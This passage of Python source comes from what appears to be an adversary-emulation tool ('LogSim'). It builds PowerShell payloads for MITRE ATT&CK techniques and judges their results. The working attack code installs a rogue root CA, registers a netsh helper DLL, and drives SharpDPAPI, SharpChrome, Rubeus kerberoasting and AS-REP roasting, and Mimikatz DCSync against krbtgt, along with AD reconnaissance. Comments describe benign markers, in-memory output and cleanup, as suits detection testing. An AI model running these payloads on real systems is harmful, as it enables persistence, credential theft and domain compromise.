        "{ $ours = $true } } catch {} }\n"
        "}\n"
        "if ($ours) { Remove-Item -Path $base -Recurse -Force -ErrorAction SilentlyContinue }\n"
        "if (Test-Path $marker) { Remove-Item -Force $marker -ErrorAction SilentlyContinue }\n"
        "$key_present = Test-Path $base\n"
        "@{ removed = $true; key_present = $key_present } | ConvertTo-Json -Compress\n"
    )


def _root_ca_install_execute(params):
    tag = params["tag"]
    cer = _p(tag, "ca.cer")
    subject = f"CN=LogSim {tag} Root CA"
    return (
        _h() +
        "$cer = " + _q(cer) + "\n"
        "$subject = " + _q(subject) + "\n"
        "$r = [ordered]@{ technique = 'root_ca_install'; cer = $cer; subject = $subject }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $cer) | Out-Null\n"
        "if (Test-Path $cer) { Remove-Item -Force $cer -ErrorAction SilentlyContinue }\n"
        "try {\n"
        "  $cert = New-SelfSignedCertificate -Subject $subject "
        "-FriendlyName ('LogSim ' + " + _q(tag) + " + ' Root CA') "
        "-CertStoreLocation 'Cert:\\CurrentUser\\My' -NotAfter (Get-Date).AddDays(2) "
        "-KeyUsage CertSign,CRLSign,DigitalSignature "
        "-TextExtension @('2.5.29.19={text}CA=true&pathlength=0') -ErrorAction Stop\n"
        "  $r.thumbprint = $cert.Thumbprint\n"
        "  $r.created = $true\n"
        "  Export-Certificate -Cert $cert -FilePath $cer -Force -ErrorAction Stop | Out-Null\n"
        "  $r.exported = Test-Path $cer\n"
        "} catch { $r.created = $false; $r.exec_error = $_.Exception.Message }\n"
        "if ($r.created -and $r.exported) {\n"
        "  try {\n"
        "    Import-Certificate -FilePath $cer -CertStoreLocation 'Cert:\\LocalMachine\\Root' "
        "-ErrorAction Stop | Out-Null\n"
        "    $r.store = 'LocalMachine\\Root'\n"
        "  } catch {\n"
        "    $r.import_error = $_.Exception.Message\n"
        "    try {\n"
        "      $out = (& certutil.exe -f -addstore root $cer 2>&1 | Out-String)\n"
        "      if ($LASTEXITCODE -eq 0) { $r.store = 'LocalMachine\\Root'; $r.certutil_rc = 0 }\n"
        "      else { $r.certutil_rc = $LASTEXITCODE; $r.exec_error = $out.Trim() }\n"
        "    } catch { $r.exec_error = $_.Exception.Message }\n"
        "  }\n"
        "  $cuPath = 'Cert:\\CurrentUser\\Root\\' + $r.thumbprint\n"
        "  $lmPath = 'Cert:\\LocalMachine\\Root\\' + $r.thumbprint\n"
        "  $r.in_current_user_root = Test-Path $cuPath\n"
        "  $r.in_local_machine_root = Test-Path $lmPath\n"
        "  $r.installed = ($r.in_current_user_root -or $r.in_local_machine_root)\n"
        "  if (-not $r.installed) {\n"
        "    try {\n"
        "      $owned = Get-ChildItem -Path 'Cert:\\CurrentUser\\My' -ErrorAction SilentlyContinue | "
        "Where-Object { $_.Thumbprint -eq $r.thumbprint }\n"
        "      foreach ($oc in $owned) { Remove-Item -Path $oc.PSPath -Force -ErrorAction SilentlyContinue }\n"
        "      if (Test-Path $cer) { Remove-Item -Force $cer -ErrorAction SilentlyContinue }\n"
        "      $r.rolled_back = (-not (Test-Path $cer)) -and "
        "(-not (Test-Path ('Cert:\\CurrentUser\\My\\' + $r.thumbprint)))\n"
        "    } catch { $r.rollback_error = $_.Exception.Message }\n"
        "  }\n"
        "  if ($r.installed) {\n"
        "    if ($r.in_current_user_root) { $r.store = 'CurrentUser\\Root' }\n"
        "    elseif ($r.in_local_machine_root) { $r.store = 'LocalMachine\\Root' }\n"
        "    try {\n"
        "      $rootCert = $null\n"
        "      if ($r.in_current_user_root) { $rootCert = Get-Item -Path $cuPath -ErrorAction Stop }\n"
        "      else { $rootCert = Get-Item -Path $lmPath -ErrorAction Stop }\n"
        "      $x = [System.Security.Cryptography.X509Certificates.X509Certificate2]$rootCert\n"
        "      $chain = New-Object System.Security.Cryptography.X509Certificates.X509Chain\n"
        "      $chain.ChainPolicy.RevocationMode = 'NoCheck'\n"
        "      $r.trusted = $chain.Build($x)\n"
        "      $statuses = @()\n"
        "      foreach ($st in $chain.ChainStatus) { $statuses += [string]$st.Status }\n"
        "      if ($statuses.Count -gt 0) { $r.chain_status = ($statuses -join ',') }\n"
        "    } catch { $r.trusted = $false; $r.verify_error = $_.Exception.Message }\n"
        "    if ($r.trusted) { "
        "$r.result = 'self-signed root CA installed in ' + $r.store + ' and chain-validated' }\n"
        "    else { "
        "$r.result = 'self-signed root CA installed in ' + $r.store + ' (chain validation not confirmed)' }\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _root_ca_install_cleanup(params):
    tag = params["tag"]
    cer = _p(tag, "ca.cer")
    subject = f"CN=LogSim {tag} Root CA"
    return (
        "$cer = " + _q(cer) + "\n"
        "$subject = " + _q(subject) + "\n"
        "$r = [ordered]@{ removed = $true; left = 0 }\n"
        "$stores = @('Cert:\\CurrentUser\\My', 'Cert:\\CurrentUser\\Root', "
        "'Cert:\\LocalMachine\\Root', 'Cert:\\LocalMachine\\My')\n"
        "foreach ($s in $stores) {\n"
        "  try {\n"
        "    $hits = @(Get-ChildItem -Path $s -ErrorAction SilentlyContinue | "
        "Where-Object { $_.Subject -eq $subject })\n"
        "    foreach ($c in $hits) {\n"
        "      try { Remove-Item -Path $c.PSPath -Force -ErrorAction Stop } "
        "catch { $r.remove_error = $_.Exception.Message }\n"
        "    }\n"
        "  } catch { $r.scan_error = $_.Exception.Message }\n"
        "}\n"
        "foreach ($s in $stores) {\n"
        "  try {\n"
        "    $r.left += @(Get-ChildItem -Path $s -ErrorAction SilentlyContinue | "
        "Where-Object { $_.Subject -eq $subject }).Count\n"
        "  } catch {}\n"
        "}\n"
        "$r.removed = ($r.left -eq 0)\n"
        "if (Test-Path $cer) { Remove-Item -Force $cer -ErrorAction SilentlyContinue }\n"
        "$r.cer_present = Test-Path $cer\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _root_ca_install_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("installed"):
        bits = [f"root CA installed in {out.get('store')} "
                f"(thumbprint {str(out.get('thumbprint') or '')[:16]}...)"]
        bits.append("chain validation " + ("confirmed" if out.get("trusted")
                                           else "not confirmed"))
        return True, "; ".join(bits)
    if out.get("exec_error"):
        return True, (f"root CA install attempted -- blocked/failed "
                      f"({str(out['exec_error'])[:120]})")
    return True, "root CA install attempted"


def _netsh_helper_dll_execute(params):
    tag = params["tag"]
    dll = _p(tag, "netshhelper.dll")
    src = _p(tag, "netshhelper.cs")
    source = (
        "using System;\n"
        "public static class LogSimNetshHelper {\n"
        f'  public const string Marker = "netshhelper-{tag}";\n'
        "}\n"
    )
    return (
        _h() +
        "$dll = " + _q(dll) + "\n"
        "$src = " + _q(src) + "\n"
        "$r = [ordered]@{ technique = 'netsh_helper_dll'; artifact = $dll }\n"
        "New-Item -ItemType Directory -Force -Path (Split-Path $dll) | Out-Null\n"
        "if (Test-Path $dll) { Remove-Item -Force $dll -ErrorAction SilentlyContinue }\n"
        "Set-Content -Path $src -Value " + _q(source) + " -Encoding ASCII\n"
        "$csc = 'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe'\n"
        "if (-not (Test-Path $csc)) { "
        "$csc = 'C:\\Windows\\Microsoft.NET\\Framework\\v4.0.30319\\csc.exe' }\n"
        "if (Test-Path $csc) {\n"
        "  try {\n"
        "    $p = Start-Process -FilePath $csc -ArgumentList '/nologo','/target:library',"
        "('/out:' + $dll),$src -PassThru -WindowStyle Hidden -Wait -ErrorAction Stop\n"
        "    $r.compiler_rc = $p.ExitCode\n"
        "    $r.staged_via = 'csc'\n"
        "  } catch { $r.compiler_error = $_.Exception.Message }\n"
        "}\n"
        "if (-not (Test-Path $dll)) {\n"
        "  try {\n"
        "    Copy-Item -Path 'C:\\Windows\\System32\\version.dll' -Destination $dll "
        "-Force -ErrorAction Stop\n"
        "    $r.staged_via = 'copied-benign-version.dll'\n"
        "  } catch { $r.exec_error = $_.Exception.Message }\n"
        "}\n"
        "if (Test-Path $dll) {\n"
        "  $r.artifact_bytes = (Get-Item $dll).Length\n"
        "  $leaf = Split-Path $dll -Leaf\n"
        "  $base = [IO.Path]::GetFileNameWithoutExtension($leaf)\n"
        "  $r.helper_name = $leaf\n"
        "  try {\n"
        "    $addOut = (& netsh.exe add helper $dll 2>&1 | Out-String)\n"
        "    $r.add_rc = $LASTEXITCODE\n"
        "    $r.add_output = $addOut.Trim()\n"
        "  } catch { $r.add_rc = -1; $r.exec_error = $_.Exception.Message }\n"
        "  $netShKey = 'HKLM:\\SOFTWARE\\Microsoft\\NetSh'\n"
        "  $found = $false\n"
        "  if (Test-Path $netShKey) {\n"
        "    $props = Get-ItemProperty -Path $netShKey -ErrorAction SilentlyContinue\n"
        "    if ($props) {\n"
        "      foreach ($p in $props.PSObject.Properties) {\n"
        "        if ($p.Name -like 'PS*') { continue }\n"
        "        $val = [string]$p.Value\n"
        "        if ($p.Name -like \"*$base*\" -or $val -like \"*$leaf*\" -or $val -like \"*$dll*\") {\n"
        "          $found = $true; $r.reg_name = $p.Name; $r.reg_value = $val\n"
        "        }\n"
        "      }\n"
        "    }\n"
        "  }\n"
        "  $r.registered = $found\n"
        "  if ($r.registered) {\n"
        "    try {\n"
        "      $trigOut = (& netsh.exe interface show interface 2>&1 | Out-String)\n"
        "      $r.netsh_trigger_rc = $LASTEXITCODE\n"
        "      $r.netsh_output = $trigOut.Trim()\n"
        "      $r.triggered = $true\n"
        "    } catch { $r.triggered = $false; $r.exec_error = $_.Exception.Message }\n"
        "    $r.result = 'netsh helper DLL registered and netsh invoked to load registered helpers'\n"
        "  }\n"
        "}\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _netsh_helper_dll_cleanup(params):
    tag = params["tag"]
    dll = _p(tag, "netshhelper.dll")
    src = _p(tag, "netshhelper.cs")
    return (
        "$dll = " + _q(dll) + "\n"
        "$src = " + _q(src) + "\n"
        "$leaf = Split-Path $dll -Leaf\n"
        "$base = [IO.Path]::GetFileNameWithoutExtension($leaf)\n"
        "$r = [ordered]@{ removed = $true; registered = $false }\n"
        "foreach ($arg in @($dll, $leaf, $base)) {\n"
        "  try { & netsh.exe delete helper $arg 2>&1 | Out-Null } catch {}\n"
        "}\n"
        "$netShKey = 'HKLM:\\SOFTWARE\\Microsoft\\NetSh'\n"
        "if (Test-Path $netShKey) {\n"
        "  $props = Get-ItemProperty -Path $netShKey -ErrorAction SilentlyContinue\n"
        "  if ($props) {\n"
        "    foreach ($p in @($props.PSObject.Properties)) {\n"
        "      if ($p.Name -like 'PS*') { continue }\n"
        "      $val = [string]$p.Value\n"
        "      if ($p.Name -like \"*$base*\" -or $p.Name -like \"*$leaf*\" -or "
        "$val -like \"*$leaf*\" -or $val -like \"*$dll*\") {\n"
        "        try { Remove-ItemProperty -Path $netShKey -Name $p.Name -ErrorAction Stop } "
        "catch { $r.reg_error = $_.Exception.Message }\n"
        "      }\n"
        "    }\n"
        "  }\n"
        "  $props2 = Get-ItemProperty -Path $netShKey -ErrorAction SilentlyContinue\n"
        "  if ($props2) {\n"
        "    foreach ($p in $props2.PSObject.Properties) {\n"
        "      if ($p.Name -like 'PS*') { continue }\n"
        "      $val = [string]$p.Value\n"
        "      if ($p.Name -like \"*$base*\" -or $p.Name -like \"*$leaf*\" -or "
        "$val -like \"*$leaf*\" -or $val -like \"*$dll*\") { $r.registered = $true }\n"
        "    }\n"
        "  }\n"
        "}\n"
        "foreach ($p in @($dll, $src)) { if (Test-Path $p) { "
        "Remove-Item -Force $p -ErrorAction SilentlyContinue } }\n"
        "$r.artifact_present = Test-Path $dll\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _netsh_helper_dll_judge(rc, out):
    if not out:
        return False, f"no result from payload (rc={rc})"
    if out.get("registered"):
        return True, (f"netsh helper registered ({out.get('reg_name') or out.get('artifact')}) "
                      f"and netsh invoked (rc={out.get('netsh_trigger_rc')})")
    if out.get("add_rc") == 0:
        return True, ("netsh add helper returned 0 (entry not matched in registry "
                      "during verification)")
    if out.get("exec_error"):
        return True, (f"netsh helper DLL attempt blocked/failed "
                      f"({str(out['exec_error'])[:120]})")
    return True, (f"netsh add helper attempted (rc={out.get('add_rc')}) -- "
                  f"{str(out.get('add_output') or 'no output')[:100]}")


ACTIVITY_PAYLOADS.update({
    "registry_run_key": {
        "description": "write a benign command under HKCU ...\\Run, verify and run it, "
                       "then remove the value and marker in cleanup (T1547.001)",
        "execute": _registry_run_key_execute, "cleanup": _registry_run_key_cleanup,
        "judge": _judge("Registry Run key"), "needs": ("tag",)},
    "powershell_profile_persist": {
        "description": "append a benign marker command to CurrentUserAllHosts profile, "
                       "trigger child powershell.exe, restore the profile, remove marker "
                       "in cleanup (T1546.013)",
        "execute": _powershell_profile_persist_execute,
        "cleanup": _powershell_profile_persist_cleanup,
        "judge": _judge("PowerShell profile persistence"), "needs": ("tag",)},
    "fodhelper_uac_bypass": {
        "description": "HKCU ms-settings command hijack, launch fodhelper.exe to run "
                       "the benign marker command, remove keys and marker in cleanup "
                       "(T1548.002)",
        "execute": _fodhelper_uac_bypass_execute,
        "cleanup": _fodhelper_uac_bypass_cleanup,
        "judge": _judge("Fodhelper UAC bypass"), "needs": ("tag",)},
    "root_ca_install": {
        "description": "create a harmless self-signed root CA and trust it in the "
                       "machine Root store (certutil fallback), chain-validate it, "
                       "roll back on failure, remove it in cleanup (T1553.004)",
        "execute": _root_ca_install_execute, "cleanup": _root_ca_install_cleanup,
        "judge": _root_ca_install_judge, "needs": ("tag",)},
    "netsh_helper_dll": {
        "description": "stage a tiny benign DLL, register it with netsh add helper, "
                       "invoke netsh to load helpers, delete the helper/registry value "
                       "and artifact in cleanup (T1546.007)",
        "execute": _netsh_helper_dll_execute, "cleanup": _netsh_helper_dll_cleanup,
        "judge": _netsh_helper_dll_judge, "needs": ("tag",)},
})


# ---------------------------------------------------------------------------
# Tranche 8 -- DPAPI/browser credential harvest (chain-native, staged tools)
#
# The tools are staged by the Kickstarter under C:\ProgramData\LogSim. Output is
# captured in memory only and summarized (byte count / creds-seen flag) so no
# harvested secret is written to disk; cleanup is a no-op because the master
# binaries stay staged in the tools dir. Missing tool => missing:true (judge False).
# ---------------------------------------------------------------------------

def _sharpdpapi_execute(params):
    return (
        _h() +
        _tool_guard(SHARPDPAPI) +
        "$r = [ordered]@{ technique = 'sharpdpapi'; exe = $exe }\n"
        "try {\n"
        "  $o = & $exe machinetriage 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE\n"
        "  $r.executed = $true\n"
        "  $r.output_bytes = $o.Length\n"
        "  $r.creds_seen = [bool]($o -match 'Credentials|MasterKey|Password|"
        "Certificate|NTLM|Machine') \n"
        "  $r.result = ('SharpDPAPI machinetriage ran (' + $r.output_bytes + "
        "' bytes of DPAPI output inspected in memory)')\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _sharpchrome_execute(params):
    return (
        _h() +
        _tool_guard(SHARPCHROME) +
        "$r = [ordered]@{ technique = 'sharpchrome'; exe = $exe }\n"
        "try {\n"
        "  $o = & $exe logins 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE\n"
        "  $r.executed = $true\n"
        "  $r.output_bytes = $o.Length\n"
        "  $r.creds_seen = [bool]($o -match 'Password|Login|Username|Cookie|URL') \n"
        "  $r.result = ('SharpChrome logins ran (' + $r.output_bytes + "
        "' bytes of browser-credential output inspected in memory)')\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


ACTIVITY_PAYLOADS.update({
    "sharpdpapi": {
        "description": "staged SharpDPAPI machinetriage harvests DPAPI machine "
                       "masterkeys/credentials/certs; output is inspected in memory "
                       "only, never written to disk (T1555.004)",
        "execute": _sharpdpapi_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("SharpDPAPI DPAPI harvest", "SharpDPAPI.exe"),
        "needs": ("tag",)},
    "sharpchrome": {
        "description": "staged SharpChrome logins extracts browser login data; output "
                       "is inspected in memory only, never written to disk (T1555.003)",
        "execute": _sharpchrome_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("SharpChrome browser harvest", "SharpChrome.exe"),
        "needs": ("tag",)},
})


# ---------------------------------------------------------------------------
# Tranche 8b -- Kerberos / Active Directory chain payloads (staged tools)
#
# Every payload runs its read-only/collection action but explicitly records
# `domain_joined`; on a workgroup host the tool still launches (so its process
# telemetry is produced) and fails gracefully with explicit output/rc fields.
# Nothing here writes to AD: Whisker only lists, Certify only finds, DCSync is a
# credential attempt whose output is inspected in memory only.
# ---------------------------------------------------------------------------

_AD_HELPERS = (
    "function Test-LogSimDomainJoined {\n"
    "  try { return [bool](Get-CimInstance Win32_ComputerSystem -ErrorAction Stop).PartOfDomain } "
    "catch {}\n"
    "  return [bool]$env:USERDNSDOMAIN\n"
    "}\n"
    "function Get-LogSimDomainName {\n"
    "  if ($env:USERDNSDOMAIN) { return [string]$env:USERDNSDOMAIN }\n"
    "  try { return [string](Get-CimInstance Win32_ComputerSystem -ErrorAction Stop).Domain } "
    "catch {}\n"
    "  return ''\n"
    "}\n"
)


def _sharphound_recon_execute(params):
    tag = params["tag"]
    outdir = _p(tag, "bloodhound")
    out, errf = _p(tag, "bloodhound.out"), _p(tag, "bloodhound.err")
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(SHARPHOUND) +
        "$outdir = " + _q(outdir) + "\n"
        "$out = " + _q(out) + "\n"
        "$errf = " + _q(errf) + "\n"
        "$r = [ordered]@{ technique = 'sharphound_recon'; exe = $exe; outdir = $outdir }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "$r.domain = Get-LogSimDomainName\n"
        "New-Item -ItemType Directory -Force -Path $outdir | Out-Null\n"
        "try {\n"
        "  $p = Start-Process -FilePath $exe -ArgumentList '-c','Default',"
        "'--outputdirectory',$outdir,'--nozip' -PassThru -WindowStyle Hidden "
        "-RedirectStandardOutput $out -RedirectStandardError $errf -ErrorAction Stop\n"
        "  $r.executed = $true\n"
        "  try { Wait-Process -Id $p.Id -Timeout 90 -ErrorAction Stop } "
        "catch { if (-not $p.HasExited) { Stop-Process -Id $p.Id -Force -ErrorAction SilentlyContinue; "
        "$r.timed_out = $true } }\n"
        "  if ($p.HasExited) { try { $r.rc = $p.ExitCode } catch {} }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r.artifacts = @(Get-ChildItem -Path $outdir -File -ErrorAction SilentlyContinue).Count\n"
        "$r.output_bytes = 0\n"
        "if (Test-Path $out) { $r.output_bytes = (Get-Item $out).Length }\n"
        "$tail = ''\n"
        "if (Test-Path $out) { $tail = (Get-Content -Path $out -Raw -ErrorAction SilentlyContinue) }\n"
        "if (-not $tail -and (Test-Path $errf)) { $tail = (Get-Content -Path $errf -Raw -ErrorAction SilentlyContinue) }\n"
        "if ($tail) { $r.output_excerpt = ([string]$tail).Trim().Substring(0, "
        "[Math]::Min(200, ([string]$tail).Trim().Length)) }\n"
        "if ($r.domain_joined) { $r.result = ('SharpHound Default collection ran (artifacts=' + "
        "$r.artifacts + ', rc=' + $r.rc + ')') }\n"
        "else { $r.result = 'SharpHound ran on a non-domain-joined host (collection failed gracefully)' }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _sharphound_cleanup(params):
    return _rm_cleanup(lambda p: [_p(p["tag"], "bloodhound"),
                                  _p(p["tag"], "bloodhound.out"),
                                  _p(p["tag"], "bloodhound.err")])(params)


def _domain_trust_recon_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        "$r = [ordered]@{ technique = 'domain_trust_recon' }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "$r.domain = Get-LogSimDomainName\n"
        "try {\n"
        "  $o1 = (& nltest.exe /domain_trusts /all_trusts 2>&1 | Out-String)\n"
        "  $r.trusts_rc = $LASTEXITCODE; $r.trusts_bytes = $o1.Length\n"
        "  $r.trust_records = @($o1 -split \"`r?`n\" | Where-Object { "
        "$_ -match '^\\s*\\d+\\s+' }).Count\n"
        "  $dclist = ''\n"
        "  if ($r.domain) { $dclist = (& nltest.exe /dclist:$($r.domain) 2>&1 | Out-String) }\n"
        "  $r.dc_list_rc = $LASTEXITCODE; $r.dc_list_bytes = $dclist.Length\n"
        "  $r.executed = $true\n"
        "  if ($r.domain_joined) { $r.result = 'nltest domain trust/DC discovery ran' }\n"
        "  else { $r.result = 'nltest ran on a non-domain-joined host (no trusts returned)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _domain_group_enum_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        "$r = [ordered]@{ technique = 'domain_group_enum' }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "try {\n"
        "  $da = (& net.exe group 'Domain Admins' /domain 2>&1 | Out-String)\n"
        "  $r.domain_admins_rc = $LASTEXITCODE; $r.domain_admins_bytes = $da.Length\n"
        "  $ea = (& net.exe group 'Enterprise Admins' /domain 2>&1 | Out-String)\n"
        "  $r.enterprise_admins_rc = $LASTEXITCODE; $r.enterprise_admins_bytes = $ea.Length\n"
        "  $r.members_seen = [bool](($da + $ea) -match 'Administrator|Admin|Member') \n"
        "  $r.executed = $true\n"
        "  if ($r.domain_joined) { $r.result = 'net group domain-group enumeration ran' }\n"
        "  else { $r.result = 'net group ran on a non-domain-joined host (no domain groups)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _rubeus_kerberoast_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(RUBEUS) +
        "$r = [ordered]@{ technique = 'rubeus_kerberoast'; exe = $exe }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "try {\n"
        "  $o = & $exe kerberoast 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true; $r.output_bytes = $o.Length\n"
        "  $r.hashes_seen = [bool]($o -match 'krb5tgs|Kerberoastable')\n"
        "  if ($r.domain_joined) { $r.result = 'Rubeus kerberoast ran (TGS hashes inspected in memory)' }\n"
        "  else { $r.result = 'Rubeus kerberoast ran on a non-domain-joined host (failed gracefully)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _rubeus_asreproast_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(RUBEUS) +
        "$r = [ordered]@{ technique = 'rubeus_asreproast'; exe = $exe }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "try {\n"
        "  $o = & $exe asreproast 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true; $r.output_bytes = $o.Length\n"
        "  $r.hashes_seen = [bool]($o -match 'krb5asrep|AS-REP')\n"
        "  if ($r.domain_joined) { $r.result = 'Rubeus asreproast ran (AS-REP hashes inspected in memory)' }\n"
        "  else { $r.result = 'Rubeus asreproast ran on a non-domain-joined host (failed gracefully)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _rubeus_ticket_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(RUBEUS) +
        "$r = [ordered]@{ technique = 'rubeus_ticket'; exe = $exe }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "try {\n"
        "  $o = & $exe klist 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true; $r.output_bytes = $o.Length\n"
        "  $r.tickets_seen = [bool]($o -match 'Ticket|Service|krbtgt|Client')\n"
        "  $r.result = 'Rubeus klist enumerated the Kerberos ticket cache (read-only)'\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _mimikatz_dcsync_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(MIMIKATZ) +
        "$r = [ordered]@{ technique = 'mimikatz_dcsync'; exe = $exe }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "$dom = Get-LogSimDomainName\n"
        "if (-not $dom) { $dom = 'logsim.invalid' }\n"
        "$r.domain = $dom\n"
        "try {\n"
        "  $o = & $exe 'privilege::debug' 'lsadump::dcsync' ('/domain:' + $dom) "
        "'/user:krbtgt' 'exit' 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true; $r.output_bytes = $o.Length\n"
        "  $r.hash_seen = [bool]($o -match 'NTLM|krbtgt|Hash') \n"
        "  if ($r.domain_joined) { $r.result = 'Mimikatz DCSync attempt ran against the domain (output in memory)' }\n"
        "  else { $r.result = 'Mimikatz DCSync attempt ran on a non-domain-joined host (failed gracefully)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _whisker_shadow_cred_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(WHISKER) +
        "$r = [ordered]@{ technique = 'whisker_shadow_cred'; exe = $exe; mode = 'read-only list' }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "$target = $env:COMPUTERNAME + '$'\n"
        "try {\n"
        "  $o = & $exe list ('/target:' + $target) 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true; $r.output_bytes = $o.Length\n"
        "  $r.key_credentials_seen = [bool]($o -match 'KeyCredential|DeviceID|msDS')\n"
        "  $r.target = $target\n"
        "  if ($r.domain_joined) { $r.result = 'Whisker listed msDS-KeyCredentialLink for this computer (read-only)' }\n"
        "  else { $r.result = 'Whisker ran on a non-domain-joined host (failed gracefully)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


def _certify_adcs_execute(params):
    return (
        _h() +
        _AD_HELPERS +
        _tool_guard(CERTIFY) +
        "$r = [ordered]@{ technique = 'certify_adcs'; exe = $exe }\n"
        "$r.domain_joined = Test-LogSimDomainJoined\n"
        "try {\n"
        "  $o = & $exe find /vulnerable 2>&1 | Out-String\n"
        "  $r.rc = $LASTEXITCODE; $r.executed = $true; $r.output_bytes = $o.Length\n"
        "  $r.vulnerable_seen = [bool]($o -match 'Vulnerable|ESC[1-8]|Certificate Template')\n"
        "  if ($r.domain_joined) { $r.result = 'Certify find /vulnerable enumerated ADCS templates' }\n"
        "  else { $r.result = 'Certify ran on a non-domain-joined host (failed gracefully)' }\n"
        "} catch { $r.executed = $false; $r.exec_error = $_.Exception.Message }\n"
        "$r | ConvertTo-Json -Compress\n"
    )


ACTIVITY_PAYLOADS.update({
    "sharphound_recon": {
        "description": "staged SharpHound Default AD collection into a per-tag output "
                       "dir (cleaned up), summarized in memory; domain-joined flag "
                       "reported and non-domain failure handled gracefully (T1087.002)",
        "execute": _sharphound_recon_execute, "cleanup": _sharphound_cleanup,
        "judge": _tool_judge("SharpHound AD recon", "SharpHound.exe"),
        "needs": ("tag",)},
    "domain_trust_recon": {
        "description": "nltest /domain_trusts /all_trusts and /dclist domain trust "
                       "discovery (read-only, T1482)",
        "execute": _domain_trust_recon_execute, "cleanup": _noop_cleanup,
        "judge": _judge("domain trust discovery"), "needs": ()},
    "domain_group_enum": {
        "description": "net group Domain Admins / Enterprise Admins /domain group "
                       "enumeration (read-only, T1069.002)",
        "execute": _domain_group_enum_execute, "cleanup": _noop_cleanup,
        "judge": _judge("domain group enumeration"), "needs": ()},
    "rubeus_kerberoast": {
        "description": "staged Rubeus kerberoast attempts TGS harvesting; output "
                       "inspected in memory only (T1558.003)",
        "execute": _rubeus_kerberoast_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("Rubeus Kerberoasting", "Rubeus.exe"),
        "needs": ("tag",)},
    "rubeus_asreproast": {
        "description": "staged Rubeus asreproast attempts AS-REP roasting; output "
                       "inspected in memory only (T1558.004)",
        "execute": _rubeus_asreproast_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("Rubeus AS-REP Roasting", "Rubeus.exe"),
        "needs": ("tag",)},
    "rubeus_ticket": {
        "description": "staged Rubeus klist enumerates the Kerberos ticket cache "
                       "(read-only Pass-the-Ticket prep, T1550.003)",
        "execute": _rubeus_ticket_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("Rubeus ticket enumeration", "Rubeus.exe"),
        "needs": ("tag",)},
    "mimikatz_dcsync": {
        "description": "staged Mimikatz lsadump::dcsync attempt for krbtgt; output "
                       "inspected in memory only, fails gracefully off-domain (T1003.006)",
        "execute": _mimikatz_dcsync_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("Mimikatz DCSync attempt", "mimikatz.exe"),
        "needs": ("tag",)},
    "whisker_shadow_cred": {
        "description": "staged Whisker read-only list of this computer's "
                       "msDS-KeyCredentialLink (Shadow Credentials prep, T1098)",
        "execute": _whisker_shadow_cred_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("Whisker shadow-credential enumeration", "Whisker.exe"),
        "needs": ("tag",)},
    "certify_adcs": {
        "description": "staged Certify find /vulnerable enumerates ADCS certificate "
                       "templates (read-only, T1649)",
        "execute": _certify_adcs_execute, "cleanup": _noop_cleanup,
        "judge": _tool_judge("Certify ADCS reconnaissance", "Certify.exe"),
        "needs": ("tag",)},
})


# ---------------------------------------------------------------------------
# Tranche 8c -- Privilege escalation toolkit
#
# Alternative UAC bypass variants (computerdefaults / sdclt / silentcleanup,
# plus the existing cmstp INF payload used in the chain), staged token
